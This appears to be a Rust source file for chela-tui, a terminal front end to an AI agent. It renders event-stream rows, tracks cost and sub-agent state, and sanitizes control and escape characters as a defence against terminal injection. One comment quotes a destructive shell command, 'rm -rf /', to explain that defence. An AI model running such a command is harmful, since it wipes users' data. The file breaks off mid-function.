//! stream-json event → transcript lines + live-strip state.
//! Event shapes follow DESIGN.md §7 and ground-truth from `chela-transport::Event`
//! (its field names win over DESIGN.md prose where the two disagree, since DESIGN.md
//! predates several of the exact shapes — see PR body for the specific gaps).

use std::collections::{HashMap, VecDeque};
use std::sync::atomic::{AtomicBool, Ordering};
use std::time::{Duration, Instant};

use ratatui::style::{Color, Modifier, Style};
use ratatui::text::{Line, Span};
use serde_json::{json, Value};

use crate::approval::PendingApproval;
use crate::queue::InputFact;

pub type Logical = Vec<Span<'static>>;

/// chela#869/#871: `n/a` for an unknown cost, `+ n/a` when some spend is not in the figure.
pub fn cost_label(cost: Option<f64>, partial: bool) -> String {
    match cost {
        None => "n/a".to_string(),
        Some(c) if partial => format!("${c:.2} + n/a"),
        Some(c) => format!("${c:.2}"),
    }
}

/// chela#869: a close event's `usage` counts calls whose spend is in no cost figure.
fn usage_partial(v: &Value) -> bool {
    let count = |k: &str| v["usage"][k].as_u64().unwrap_or(0);
    count("unpriced_calls") > 0 || count("usage_missing_calls") > 0
}

/// chela#871 R2: the calls a close's cost prices, from its counters (a zero-call `0.0` close
/// prices none). R3: a close with no `usage` (pre-#758 wire) prices one only when its cost is
/// above zero, so a legacy `0.0` close cannot turn `n/a` into `$0.00`.
fn priced_calls(v: &Value, cost: f64) -> u64 {
    let Some(usage) = v.get("usage").filter(|u| u.is_object()) else {
        return u64::from(cost > 0.0);
    };
    let count = |k: &str| usage[k].as_u64().unwrap_or(0);
    count("calls").saturating_sub(count("unpriced_calls") + count("usage_missing_calls"))
}

/// chela#871 R2: a task or process close counts calls no `turn_end` did (a side call after
/// the last turn); its counters, or a missing cost over counted calls, mark the total partial.
/// R3 (codex AC7): a close's cost is authoritative for its scope, so the priced spend of side
/// calls no `turn_end` carried (a `/compact` summariser) joins the total here — only the part
/// not already counted (`counted`), so nothing is added twice. R4 (codex AC7): whether it
/// prices a call is read from its counters beyond the priced calls already counted, not from
/// the dollars it adds (a priced zero-token call adds $0.00; float noise adds ~1e-17).
/// Returns the dollars and priced calls it added.
fn close_marks_partial(
    live: &mut Live,
    v: &Value,
    cost_key: &str,
    counted: (f64, u64),
) -> (f64, u64) {
    let calls = v["usage"]["calls"].as_u64().unwrap_or(0);
    live.cost_partial |= usage_partial(v) || (v.get(cost_key).is_none() && calls > 0);
    let Some(cost) = v.get(cost_key).and_then(Value::as_f64) else {
        return (0.0, 0);
    };
    let added = Some(cost - counted.0).filter(|a| *a > 1e-9).unwrap_or(0.0);
    let priced = priced_calls(v, cost).saturating_sub(counted.1);
    live.cost += added;
    live.cost_priced |= priced > 0;
    (added, priced)
}

impl Live {
    /// Keeps `batches` by what chela answers (`orchestrate_repl.rs`).
    pub fn batch_line(&mut self, line: &str) {
        if let Some(said) = line.strip_prefix("[orchestrate] batch ") {
            let mut words = said.split(' ');
            let id = words.next();
            let ended = matches!(words.next(), Some("exited" | "killed"));
            if ended || said.contains(" is still running;") {
                // The id may run again under another pid; an older chela names no pid here.
                let told = |pid: &str| said.contains(pid) || !said.contains("(pid ");
                self.batches.retain(|batch| {
                    let (own, pid) = batch.split_once(' ').unwrap_or_default();
                    Some(own) != id || !told(pid)
                });
                return;
            }
        }
        // What the other `/orchestrate` commands answer; the rest is about the oldest start.
        let Some(said) = line.strip_prefix("[orchestrate] ") else {
            return;
        };
        let started = said.starts_with("started batch ");
        let other = [
            "status ",
            "usage: /orchestrate",
            "sent SIGTERM to ",
            "could not signal ",
            "no running batch ",
            "no batch was started ",
        ];
        let parts = [" is already stopping;", " state unknown ", "; log "];
        if !started
            && (other.iter().any(|o| said.starts_with(o)) || parts.iter().any(|p| said.contains(p)))
        {
            return;
        }
        if let Some(asked) = self.batches.iter().position(|batch| batch == ASKED) {
            self.batches.remove(asked);
        }
        if let Some(batch) = line.strip_prefix("[orchestrate] started batch ") {
            let batch = batch.split(": ").next().unwrap_or(batch);
            self.batches.push(crate::scrub::scrub(batch));
        }
    }

    pub fn process_ended(&self) -> bool {
        self.ended
    }

    /// Busy goes back to what chela still does.
    pub fn settle(&mut self) {
        self.busy = self.turn_open
            || self.input_turn
            || !self.compacts.is_empty()
            || self.proposals.iter().any(|(_, approves)| *approves)
            || !self.promoted_steers.is_empty();
    }

    pub fn input_turn_taken(&mut self) {
        (self.busy, self.input_turn) = (true, true);
    }

    /// A taken turn was refused after all: it starts nothing.
    pub fn input_turn_failed(&mut self) {
        self.input_turn = false;
        self.settle();
    }

    /// chela#871: the session's running cost — `n/a` while no turn could be priced, and
    /// `+ n/a` once a turn's spend is missing from it.
    pub fn session_cost(&self) -> String {
        let known = self.cost_priced || !self.cost_partial;
        cost_label(known.then_some(self.cost), self.cost_partial)
    }
}

/// In `Live::batches`: an `/orchestrate` that chela has not answered yet.
pub const ASKED: &str = "of an unanswered /orchestrate";

/// #467, #468: the most skills, or agents, read from a `process_start`.
const START_LIST: usize = 200;

/// The most open tool calls remembered by id (`Live::tool_names`).
const TOOL_NAMES: usize = 256;

/// #456: the most lines of one tool output kept for ctrl+o, and the most characters of each.
const OUTPUT_ROWS: usize = 200;
const ROW_CHARS: usize = 1000;

/// #457: what a closed session's exit code (or last error) means, and the next command.
/// It promises only what a new start does: no resume of the closed session. `model` is the
/// session's model as shown (`Live::model`); it is put into the command only when it is a
/// plain token of at most 64 chars, so the row stays one command that can be pasted.
/// `sandboxed`: commands could run in a sandbox. `sandbox_failed`: the sandbox could not start.
pub fn closing_hint(
    exit: Option<i64>,
    error_code: &str,
    model: &str,
    (sandboxed, sandbox_failed): (bool, bool),
) -> Option<String> {
    let plain = |c: char| c.is_ascii_alphanumeric() || "._:/@+-".contains(c);
    let fits = |m: &&str| !m.is_empty() && !m.starts_with('-') && m.chars().count() <= 64;
    let model = Some(model).filter(fits).filter(|m| m.chars().all(plain));
    let model = model.map_or(String::new(), |m| format!(" --model {m}"));
    match exit {
        Some(2) if sandbox_failed => Some(format!(
            "denied by policy, and the sandbox could not start here — {RESTART}"
        )),
        Some(2) if sandboxed => Some(format!(
            "denied by policy, although this session ran in a sandbox — {RESTART}"
        )),
        Some(2) => Some(format!(
            "denied by policy. Start again with: chela-tui{model} --sandbox workspace-write"
        )),
        Some(4) => {
            Some("context is full. Start a new session, and use /compact earlier next time".into())
        }
        Some(3) => Some(NO_SIGN_IN.into()),
        // Only when the exit is unknown: an auth error that was recovered is not the cause.
        None if error_code == "provider_auth" => Some(NO_SIGN_IN.into()),
        _ => None,
    }
}
const RESTART: &str = "the other restart option is --policy allow-all (see /help)";
const NO_SIGN_IN: &str = "no sign-in for this model — run chela doctor";

/// T13: the mark that starts the rows chela-tui writes when chela has exited. No other row
/// starts with it or a char like it once painted (`fence_row`), so such a row cannot be imitated.
pub fn closing_mark() -> &'static str {
    glyph("▍", "^")
}

/// The tag on a span chela-tui writes itself at the start of a row (the closing mark, a
/// glyph such as `●`): a removed modifier that draws nothing and that text from outside
/// never gets. `fence_row` leaves a row that starts with such a span alone.
fn own(style: Style) -> Style {
    style.remove_modifier(Modifier::HIDDEN)
}

/// The closing mark's style: dim, tagged as chela-tui's own.
fn closing_style() -> Style {
    own(notice_style(dim()))
}

/// A row of the closing report: the mark, then `text` dim.
pub fn closing_row(text: String) -> Logical {
    vec![
        s(format!("{} ", closing_mark()), closing_style()),
        s(text, dim()),
    ]
}

/// Chars that may pass for the closing mark, by Unicode range, in the current mode. Unicode:
/// box drawing to geometric shapes (but the full block `█` of a progress bar), the dingbat,
/// technical and wide bars, legacy-computing blocks. ASCII: `^` and its lookalikes.
fn mark_like(c: char) -> bool {
    if ascii() {
        matches!(c, '^' | 'ˆ' | '＾' | '‸' | '˄' | '⌃')
    } else {
        matches!(c, '─'..='◿' | '❘'..='❚' | '⎸' | '⏐' | '｜' | '￨' | '\u{1FB00}'..='\u{1FBFF}')
            && c != '█'
    }
}

/// T13: a painted row that is not chela-tui's own never starts with a char like the mark,
/// whatever the text and wherever it wrapped. Leading chars that some terminal may draw as
/// nothing (anything but the approval card's allowlist: format, prepend, marks) are looked
/// through. A `\` goes in front; a full row is wrapped one cluster earlier.
pub fn fence_row(
    mut row: Line<'static>,
    width: u16,
    wrap: fn(&[Span<'static>], u16) -> Vec<Line<'static>>,
) -> Vec<Line<'static>> {
    let mut chars = row.spans.iter().flat_map(|s| s.content.chars());
    let drawn = chars.find(|&c| mark_like(c) || crate::thai_words::spacing_char(c));
    let first = row.spans.iter_mut().find(|s| !s.content.is_empty());
    let Some(first) = first.filter(|_| drawn.is_some_and(mark_like)) else {
        return vec![row];
    };
    if first.style.sub_modifier.contains(Modifier::HIDDEN) {
        return vec![row];
    }
    first.content = format!("\\{}", first.content).into();
    let mut rows = wrap(&row.spans, width).into_iter();
    let mut head = rows.next().unwrap_or_default();
    if head.width() == 1 {
        // Keep the fence with the mark even if moving the whole word would separate them.
        rows = crate::wrap::wrap(&row.spans, width).into_iter();
        head = rows.next().unwrap_or_default();
    }
    // Only a 2-cell mark on a 2-cell terminal leaves no room after the `\`; no row fits there.
    let fence = head.width() > 1;
    let rest = rows.flat_map(|r| {
        if fence {
            fence_row(r, width, wrap)
        } else {
            vec![r]
        }
    });
    std::iter::once(head).chain(rest).collect()
}

/// How long with no event but `heartbeat` before AC-649-M's stuck card shows.
pub const STALL_TIMEOUT: Duration = Duration::from_secs(600);
/// The row for a prompt skipped as a repeat (same words as plain chat's stderr notice).
pub const DUPLICATE_NOTICE: &str =
    "prompt not sent: the same text was sent in the last 5 minutes; change it to send it again";

#[derive(Default)]
pub struct Live {
    pub model: String,
    pub busy: bool,
    pub tool: Option<(String, Instant)>,
    pub tool_summary: String,
    pub grouped_tools: bool,
    tool_group: crate::tool_rows::Group,
    /// #609: the last line the running `tool` printed (`tool_progress`), drawn at the strip's end.
    pub progress: String,
    /// #609: the last row drawn for a `plan` snapshot, so an unchanged count is not drawn again.
    plan_row: String,
    /// #609: the latest `plan` snapshot drew a row.
    plan_drawn: bool,
    pub turn: u64,
    /// The sum of the session's logged turn costs; see [`Live::session_cost`].
    pub cost: f64,
    /// chela#871: some turn's spend is not in `cost` (a turn with calls but no cost, or one
    /// whose usage counts unpriced or usage-missing calls).
    pub cost_partial: bool,
    /// chela#871: at least one turn logged a cost.
    pub cost_priced: bool,
    /// R3: what `cost` gained in the open task and the open process, so their closes add
    /// only the side-call spend not already counted; R4: and the priced calls it covers.
    pub task_counted: (f64, u64),
    pub process_counted: (f64, u64),
    pub events: u64,
    pub last_event: Option<Instant>,
    /// Updated by every event except `heartbeat` — AC-649-M's stuck detector reads
    /// this one, not `last_event`, so a live heartbeat stream alone cannot hide a
    /// genuinely stuck turn.
    pub last_substantive: Option<Instant>,
    pub stuck_shown: bool,
    /// The event `type` of the previous line, used only to link a `policy_block`
    /// that immediately follows a `session_note` in the same turn (AC-649-N).
    last_kind: String,
    ended: bool,
    pub pending_approval: Option<PendingApproval>,
    /// chela#471: the answered card and the id of its frame, until chela acknowledges it.
    pub answered: Option<(String, PendingApproval)>,
    /// A turn is running, by chela's own `turn_start` and `turn_end`.
    turn_open: bool,
    /// A framed prompt or retry was taken, but may not have opened a turn yet.
    input_turn: bool,
    /// The ids of the `/compact` frames chela has not answered yet: it works until it has.
    pub compacts: Vec<String>,
    /// The `/proposals` frames chela has not answered yet, and whether each one runs a proposal.
    pub proposals: VecDeque<(String, bool)>,
    /// Frame number, ack id, and text for steer notices.
    pub steers: VecDeque<(u64, String, String)>,
    /// Steers queued as prompts, in arrival order, until chela takes them.
    promoted_steers: VecDeque<String>,
    /// A merged leftover prompt was taken ahead of the queue.
    took_leftovers: bool,
    /// The batches `/orchestrate` started, until chela says that one ended or that it leaves it
    /// running: `ID (pid N)`.
    pub batches: Vec<String>,
    /// A diff `tool_result` collapsed below 100 cols (AC-649-J): the full styled
    /// lines, ready to append via ctrl+o. Inline-viewport rows are write-once —
    /// Already-flushed rows cannot be edited, so "expand" means
    /// appending the full diff as new rows, not replacing the collapsed one.
    pub last_collapsed_diff: Option<Vec<Logical>>,
    /// The last quiet group or multi-line output, scrubbed and capped for ctrl+o.
    /// It and `last_collapsed_diff` are never both set: the most recent one opens.
    pub last_output: Option<Vec<Logical>>,
    /// Call id, tool name, start time (while running), and short summary.
    /// Kept until the result, or until the oldest is dropped at `TOOL_NAMES`.
    tool_names: Vec<(String, String, Option<Instant>, String)>,
    /// #454: running sub-agents, call id to sub-agent type (`subagent_start` to `subagent_end`).
    pub agents: HashMap<String, String>,
    /// #457: `process_end.exit_code` and the last `error.code`, for the closing hint.
    pub exit_code: Option<i64>,
    pub last_error_code: String,
    /// Tool calls since the current task started (AC-649-P's `task_end` summary;
    /// `TaskEnd` itself carries no tool count, only `turns`/`cost_usd`/`duration_secs`).
    pub task_tools: u64,
    /// The most recent `turn_end.stop_reason`, read back by `task_end` since
    /// `TaskEnd` carries no stop-reason field of its own.
    pub last_stop_reason: String,
    /// The event loop sets this for a duplicate skip of agent mail (not a TUI line).
    pub skip_duplicate_notice: bool,
    /// Set when a NEW `approval_request` supersedes one that was mid-edit
    /// (`editing == true`): `apply()` has no access to `app.input`, so the
    /// event loop must reset it itself on the next tick — otherwise the
    /// in-progress edit text is left in `app.input`, orphaned and attributed
    /// to nothing (chela#651 T2 review round 3, silent-failure-hunter).
    pub pending_edit_interrupted: bool,
    /// The superseded approval's pre-edit draft (`PendingApproval.saved_draft`),
    /// to restore into `app.input` when `pending_edit_interrupted` is set —
    /// `None` means the draft was empty, not that nothing needs restoring.
    pub interrupted_draft: Option<String>,
    /// chela#1013: `process_start.input_events` — chela reports its input queue, so the
    /// TUI echoes a line when it is taken (`crate::queue`). False for an older chela.
    pub input_events: bool,
    /// A `process_start` arrived: the child said whether it reports `input_events`
    /// (BUX-2 r1, #1013 startup race).
    pub started: bool,
    /// `input_received` / `input_taken` facts for the event loop, which owns the queue.
    pub input_facts: Vec<InputFact>,
    /// #467: `process_start.skills`, for the slash list and the work panel. Empty with a
    /// chela that lists none; the description is empty with one that sends names only.
    pub skills: Vec<Listed>,
    /// chela#609: `process_start.commands`, the names chela takes as a signed `command` frame.
    pub commands: Vec<String>,
    /// #468, for the work panel: `process_start.agents`; the sub-agents of the session, in
    /// start order; and the warning row for `process_start`'s allow-all or unconfined override.
    pub agent_defs: Vec<Listed>,
    pub agent_runs: Vec<AgentRun>,
    /// 514-9: the runs dropped from `agent_runs` for its bound, so the cut has a sign.
    runs_dropped: usize,
    /// The skill the last `tool_call` named, for `skill_loaded` to not repeat its row.
    called_skill: Option<String>,
    pub unconfined: &'static str,
    /// `process_start.policy` said whether the resolved policy is allow-all; `None` while no
    /// `process_start` has come, or when it names no policy (an older chela).
    pub policy_allow_all: Option<bool>,
    /// Whether commands could run in a sandbox; old starts can leave this unknown.
    pub sandboxed: Option<bool>,
    sandbox_off: bool,
    /// The sandbox could not start, so asking for it again would not help.
    pub sandbox_failed: bool,
    pub work: crate::ledger::Reads, // #469: the work panel's Tasks and MCP tabs
}

/// A skill or an agent definition of `process_start`: name, one description line, source.
pub type Listed = (String, String, String);

/// #468: one sub-agent of the session. `state` is `running`, then the `status` of its
/// `subagent_end`; `work` is the tool count and last tool kind of its last
/// `subagent_progress`, in display form. Every text is sanitized and scrubbed (`str_of`).
#[derive(Default)]
pub struct AgentRun {
    pub call_id: String,
    pub kind: String,
    pub model: String,
    pub state: String,
    pub reason: String,
    pub running: bool,
    pub work: String,
    pub secs: Option<f64>,
    pub since: Option<Instant>, // when it started: a running row counts from here
}

#[cfg(test)]
impl Live {
    /// `last_kind` is private so other modules can't desync it from the event
    /// stream it tracks — this is the test-only door for building a `Live` with
    /// a pending approval without exposing that field more broadly.
    pub fn test_with_pending(pending_approval: PendingApproval) -> Self {
        let mut live = Live::test();
        live.pending_approval = Some(pending_approval);
        live
    }

    /// #469: a state whose work panel never runs a real chela in a unit test.
    pub fn test() -> Self {
        let mut live = Live::default();
        live.work.bin = "/nonexistent/chela-469".into();
        live
    }
}

static NO_COLOR: AtomicBool = AtomicBool::new(false);
static ASCII: AtomicBool = AtomicBool::new(false);

/// Serializes every test that toggles, or asserts on, the process-global `ASCII` and
/// `NO_COLOR` flags. `cargo test` runs tests on multiple threads, so a test reading a
/// glyph or a colour while another flips the flag flakes (#820 R1 addendum; #820 R2
/// measured 4/600 on the width sweep and named the NO_COLOR pair). Take it through
/// `display_test_lock`, which survives a lock poisoned by an earlier failing test.
#[cfg(test)]
static DISPLAY_TEST_LOCK: std::sync::Mutex<()> = std::sync::Mutex::new(());
#[cfg(test)]
pub(crate) fn display_test_lock() -> std::sync::MutexGuard<'static, ()> {
    DISPLAY_TEST_LOCK
        .lock()
        .unwrap_or_else(|poisoned| poisoned.into_inner())
}

/// Set once at startup from the `NO_COLOR` env var (AC-649-G). Not watched live.
pub fn set_no_color(v: bool) {
    NO_COLOR.store(v, Ordering::Relaxed);
}
/// Set once at startup when the locale is not UTF-8 (AC-649-H). Not watched live.
pub fn set_ascii(v: bool) {
    ASCII.store(v, Ordering::Relaxed);
}
pub fn ascii() -> bool {
    ASCII.load(Ordering::Relaxed)
}

pub fn dim() -> Style {
    if NO_COLOR.load(Ordering::Relaxed) {
        Style::new().add_modifier(Modifier::DIM)
    } else {
        Style::new().fg(Color::DarkGray)
    }
}
pub fn fg(c: Color) -> Style {
    if NO_COLOR.load(Ordering::Relaxed) {
        Style::new()
    } else {
        Style::new().fg(c)
    }
}
fn bold() -> Style {
    Style::new().add_modifier(Modifier::BOLD)
}
fn s(text: impl Into<String>, style: Style) -> Span<'static> {
    Span::styled(text.into(), style)
}
pub fn str_of(v: &Value, key: &str) -> String {
    let raw = match v.get(key) {
        Some(Value::String(x)) => x.clone(),
        Some(other) if !other.is_null() => other.to_string(),
        _ => String::new(),
    };
    crate::scrub::scrub(&sanitize(raw))
}

/// The first line of a text that is drawn on one row.
fn first_line(text: &str) -> String {
    text.lines().next().unwrap_or("").to_string()
}

/// [`str_of`] for a field drawn on one row: a line break in it never splits the row.
pub fn row_of(v: &Value, key: &str) -> String {
    first_line(&str_of(v, key))
}

/// #467, #468: the `skills` or `agents` (`key`) a `process_start` lists, at most 200 read,
/// as (name, description, source). A name that is not a string of the plain shape
/// (`slash::plain_name`) is not listed; the other two are one sanitized and scrubbed line
/// each, of at most 200 and 24 characters, empty when absent.
fn start_list(v: &Value, key: &str) -> Vec<Listed> {
    let entries = v.get(key).and_then(Value::as_array);
    let named = entries
        .into_iter()
        .flatten()
        .take(START_LIST)
        .filter_map(|e| {
            let name = e.get("name")?.as_str()?;
            let cut = |key: &str, n: usize| row_of(e, key).chars().take(n).collect::<String>();
            let entry = (name.to_string(), cut("description", 200), cut("source", 24));
            crate::slash::plain_name(name).then_some(entry)
        });
    named.collect()
}

/// One line of output as kept: a line of any length never makes a row of any length, and
/// a cut line says how many characters were left out.
pub(crate) fn bound(line: &str) -> String {
    let Some(end) = cut_end(line, ROW_CHARS) else {
        return line.to_string();
    };
    let hidden = line[end..].chars().count();
    format!("{}… {hidden} more characters not shown", &line[..end])
}

/// The byte end of the prefix of `line` kept by a cut to `max` characters, on a cluster
/// boundary (so a cluster that crosses the cut is not split).
fn cut_end(line: &str, max: usize) -> Option<usize> {
    let (at, next) = line.char_indices().nth(max)?;
    Some(
        crate::thai_words::units(&line[..at + next.len_utf8()])
            .into_iter()
            .scan(0, |end, unit| {
                *end += unit.len();
                Some(*end)
            })
            .take_while(|end| *end <= at)
            .last()
            .unwrap_or(0),
    )
}

fn bound_to(line: &str, max: usize) -> String {
    match cut_end(line, max) {
        Some(end) => format!("{}…", &line[..end]),
        None => line.to_string(),
    }
}

/// #609: a field inside a notice: its first line with text, at most 200 characters, and `…`
/// when there is more.
fn short(v: &Value, key: &str) -> String {
    let text = str_of(v, key);
    let mut lines = text.lines().filter(|l| !l.trim().is_empty());
    let mut row = bound_to(lines.next().unwrap_or(""), 200);
    if lines.next().is_some() && !row.ends_with('…') {
        row.push('…');
    }
    row
}

/// Tags a notice for wrapping. The transcript removes the flag before painting.
pub fn notice_style(style: Style) -> Style {
    style.remove_modifier(Modifier::UNDERLINED)
}

/// #609: one notice row. Only chela-tui's own words (`label`) get the colour and the own tag;
/// what the wire said (`rest`) is dim.
fn notice(mark: &str, color: Color, label: &str, rest: String) -> Vec<Logical> {
    let style = own(fg(color).add_modifier(Modifier::BOLD));
    vec![vec![s(format!("{mark} {label} "), style), s(rest, dim())]]
}

/// #456: keeps an output of more than one line for ctrl+o and returns the sign that says so.
fn keep_output(live: &mut Live, lines: &[String], tail: usize, style: Style) -> String {
    if lines.len() < 2 {
        return String::new();
    }
    live.last_output = Some(kept_rows(lines, tail, style));
    live.last_collapsed_diff = None;
    format!("  (+{} lines · ctrl+o)", lines.len() - 1)
}

/// #609: a `plan` snapshot as one line: the counts, then the step in progress.
fn plan_line(v: &Value) -> Option<String> {
    let steps = v["steps"].as_array()?;
    if steps.is_empty() {
        return Some("cleared".to_string());
    }
    let count = |status: &str| steps.iter().filter(|x| x["status"] == status).count();
    let more = if v["truncated"] == true { "+" } else { "" };
    let mut row = format!("{}/{}{more} done", count("done"), steps.len());
    for status in ["failed", "skipped"] {
        match count(status) {
            0 => {}
            n => row.push_str(&format!(", {n} {status}")),
        }
    }
    if let Some(step) = steps.iter().find(|x| x["status"] == "in_progress") {
        row.push_str(&format!(" · now: {}", short(step, "title")));
    }
    Some(row)
}

/// #456: the rows of a long output kept for ctrl+o. Head-first, but the last `tail` lines (the
/// stderr block) keep a share of the budget, so a long stdout never cuts it off whole; a sign
/// of what was left out stands at each cut, with its own count.
fn kept_rows(lines: &[String], tail: usize, style: Style) -> Vec<Logical> {
    let row = |l: &String| vec![s(format!("    {l}"), style)];
    let (n, head) = (lines.len(), lines.len().saturating_sub(tail));
    let (head_kept, tail_kept) = if n <= OUTPUT_ROWS {
        (head, tail)
    } else {
        let head_kept = head.min(OUTPUT_ROWS - tail.min(OUTPUT_ROWS / 4));
        (head_kept, tail.min(OUTPUT_ROWS - head_kept))
    };
    let sign = |hidden: usize| {
        let more = format!("    {} {hidden} more lines not shown", glyph("…", "..."));
        (hidden > 0).then(|| vec![s(more, style)])
    };
    let mut rows: Vec<Logical> = lines[..head_kept].iter().map(row).collect();
    rows.extend(sign(head - head_kept));
    rows.extend(lines[head..head + tail_kept].iter().map(row));
    rows.extend(sign(tail - tail_kept));
    rows
}

/// A number drawn only when it is a sane amount: a row never grows by hundreds of digits.
fn sane(v: &Value, key: &str) -> Option<f64> {
    v[key].as_f64().filter(|n| (0.0..=999_999.0).contains(n))
}

/// #468 r1: the first 64 chars: a field kept for the work panel is bounded on arrival.
pub fn cut(text: String) -> String {
    text.chars().take(64).collect()
}

/// 514-6: a run's id as kept: the id itself up to 64 chars; a longer one is cut to 55 and ends
/// in a hash of the whole, so two long ids that share a start are two runs.
fn run_id(id: String) -> String {
    if id.chars().count() <= 64 {
        return id;
    }
    let mut hash = std::collections::hash_map::DefaultHasher::new();
    std::hash::Hash::hash(&id, &mut hash);
    let head: String = id.chars().take(55).collect();
    format!("{head}~{:08x}", std::hash::Hasher::finish(&hash) as u32)
}

fn agent_end_reason(v: &Value, status: &str) -> String {
    if status == "ok" || !v["reason"].is_string() {
        return String::new();
    }
    row_of(v, "reason").chars().take(200).collect()
}

/// #468: a `subagent_progress` or a `subagent_end` (`ended`) for a run that is still
/// running; any other is ignored. Of the ended runs the last 20 are kept.
fn agent_run_update(live: &mut Live, v: &Value, ended: bool) {
    let id = run_id(str_of(v, "call_id"));
    let running = |r: &&mut AgentRun| r.running && r.call_id == id;
    let Some(run) = live.agent_runs.iter_mut().find(running) else {
        return;
    };
    let secs = ["elapsed_secs", "duration_secs"][usize::from(ended)];
    run.secs = sane(v, secs).or(run.secs);
    // A running row counts on from what chela last said (`since` is when it would have started).
    let start = run
        .secs
        .and_then(|n| Instant::now().checked_sub(Duration::from_secs_f64(n)));
    run.since = start.filter(|_| !ended).or(run.since);
    if let Some(n) = sane(v, "tools") {
        let (s, dot) = (if n == 1.0 { "" } else { "s" }, glyph("·", "-"));
        let kind = crate::thai_words::field_display(&cut(row_of(v, "last_tool_kind")));
        run.work = format!("{n:.0} tool{s} {dot} {kind}");
    }
    if ended {
        (run.running, run.state) = (false, cut(row_of(v, "status")));
        run.reason = agent_end_reason(v, &run.state);
        let ended = live.agent_runs.iter().filter(|r| !r.running).count();
        let oldest = live.agent_runs.iter().position(|r| !r.running);
        if let Some(at) = oldest.filter(|_| ended > 20) {
            live.agent_runs.remove(at);
        }
    }
}

/// A string field as sent, not through `sanitize`: for every `approval_request`
/// field (#984 #987, #1006 R1), which the answer echoes, approves, or decides
/// `editable` from. Shown only through `action_display`/`field_display`, which
/// escape every control char instead of silently changing it. A missing or
/// non-string field is malformed (`malformed_fields`) and falls back to `str_of`.
fn raw_of(v: &Value, key: &str) -> String {
    match v.get(key) {
        Some(Value::String(x)) => x.clone(),
        _ => str_of(v, key),
    }
}

/// Strips C0/C1 control characters (Unicode category Cc: 0x00-0x1F, 0x7F-0x9F)
/// from wire-sourced text before it becomes `Span` content, so an embedded
/// ANSI/OSC/CSI escape sequence in a subprocess-controlled string (message
/// text, tool output, policy/session-note fields) cannot reach the real
/// terminal (CWE-150). Not used for an approval's action, id or hash (`raw_of`,
/// #984 #987): those are shown only through `action_display`, which escapes them.
/// `\n` is kept — callers rely on it for line breaks.
/// `\r\n` and a lone `\r` both collapse to `\n`, so `wrap`'s line comparisons
/// (and the approval edit seed) see one line-ending convention
/// and a lone `\r` is never silently dropped (#820 R1 addendum: a dropped
/// `\r` fused "echo ok\rrm -rf /" into "echo okrm -rf /" with no break shown
/// at all — worse than the ambiguity this function exists to remove). `\t`
/// becomes a space so tab-indented text does not lose its indentation
/// (ratatui's `is_control` would otherwise drop both verbatim).
///
/// The other line breaks, VT, FF, NEL (U+0085) and the line and paragraph
/// separators (U+2028, U+2029), become `\n` like `\r`, so none of them fuses
/// two lines with no sign (#975). Format chars (Cf) are kept
/// here: ZWJ and ZWNJ join emoji and words. They are escaped where they are
/// shown instead: `action_display` escapes every one on the card, `paint_safe`
/// the zero-width ones and every bidi control on the transcript.
pub(crate) fn sanitize(input: String) -> String {
    input
        .replace("\r\n", "\n")
        .chars()
        .filter_map(|c| match c {
            '\n' | '\r' | '\u{B}' | '\u{C}' | '\u{85}' | '\u{2028}' | '\u{2029}' => Some('\n'),
            '\t' => Some(' '),
            _ if c.is_control() => None,
            _ => Some(c),
        })
        .collect()
}

/// The `approval_request` fields that are missing or not a string, or empty where
/// the answer needs a value (`id`, `tool`, `action_hash`), in wire order. Every
/// field is a `String` in `chela-transport`'s `ApprovalRequest`, so anything else
/// is a malformed frame, not a default to fill in (#976).
fn malformed_fields(v: &Value) -> Vec<&'static str> {
    [
        "id",
        "tool",
        "action",
        "action_hash",
        "tier",
        "rule",
        "reason",
    ]
    .into_iter()
    .filter(|&key| match v.get(key) {
        Some(Value::String(x)) => x.is_empty() && matches!(key, "id" | "tool" | "action_hash"),
        _ => true,
    })
    .collect()
}

/// One glyph per event-type board (AC-649-H), with an ASCII fallback for a
/// non-UTF-8 locale.
pub fn glyph(unicode: &'static str, fallback: &'static str) -> &'static str {
    if ascii() {
        fallback
    } else {
        unicode
    }
}

/// A tool's input or output as a JSON document: chela sends it as a JSON *string*; text
/// that is not JSON is `Null`.
fn json_doc(field: Option<&Value>) -> Value {
    match field {
        Some(Value::String(raw)) => serde_json::from_str(raw).unwrap_or(Value::Null),
        Some(v) => v.clone(),
        None => Value::Null,
    }
}

/// The row for a steer that chela refused with the `input_ack` `ack`.
pub fn steer_dropped(ack: &Value, text: &str) -> String {
    let mut why = row_of(ack, "reason");
    if why == "malformed" {
        why += "; an older chela has no /steer";
    } else if why == "not_delivered" {
        why += "; a turn that read it may have acted on it";
    }
    let text = crate::scrub::scrub(&sanitize(text.to_string()));
    format!("steer dropped ({why}): {text}")
}

/// One row per file of a `read_files` result, so ctrl+o can name them all, with the error of
/// a file that was not read. `None` for one file or when the document is not that shape.
fn read_files_rows(doc: &Value) -> Option<Vec<String>> {
    let files = doc["results"].as_array()?;
    if files.len() < 2
        || files
            .iter()
            .any(|file| file.get("path").and_then(Value::as_str).is_none())
    {
        return None;
    }
    Some(
        files
            .iter()
            .map(|file| {
                let mut row = row_of(file, "path");
                if file["error"].is_string() {
                    row += &format!(": {}", row_of(file, "error"));
                }
                bound(&row)
            })
            .collect(),
    )
}

/// One-line summary of the input of the tool `name` (chela sends it as a JSON *string*,
/// spike F7).
fn tool_summary(name: &str, parsed: &Value) -> String {
    if let Some(files) = parsed["files"]
        .as_array()
        .filter(|files| name == "read_files" && !files.is_empty())
    {
        let mut path = bound_to(&row_of(&files[0], "path"), 170);
        if files.len() > 1 {
            path.push_str(&format!(" (+{} more)", files.len() - 1));
        }
        return path;
    }
    // #454: a skill call is named by its skill, a sub-agent call by its type and task.
    let one = |key: &str| parsed[key].is_string().then(|| row_of(parsed, key));
    if let Some(skill) = one("skill").filter(|_| name == "skill") {
        return skill;
    }
    if let Some(kind) = one("subagent_type").filter(|_| name == "agent") {
        return match one("description").filter(|d| !d.is_empty()) {
            Some(task) => format!("{kind} · {task}"),
            None => kind,
        };
    }
    for key in ["command", "file_path", "path", "pattern", "url", "query"] {
        if let Some(Value::String(x)) = parsed.get(key) {
            // Only the first line fits a summary row; the rest is counted, not
            // dropped without a sign (#977).
            let text = crate::scrub::scrub(&sanitize(x.clone()));
            // A trailing newline hides nothing, so it is not counted.
            let mut lines = text.strip_suffix('\n').unwrap_or(&text).split('\n');
            let first = lines.next().unwrap_or("").to_string();
            let more = lines.count();
            return match more {
                0 => first,
                n => format!(
                    "{first} {} +{n} more line{}",
                    glyph("…", "..."),
                    if n == 1 { "" } else { "s" }
                ),
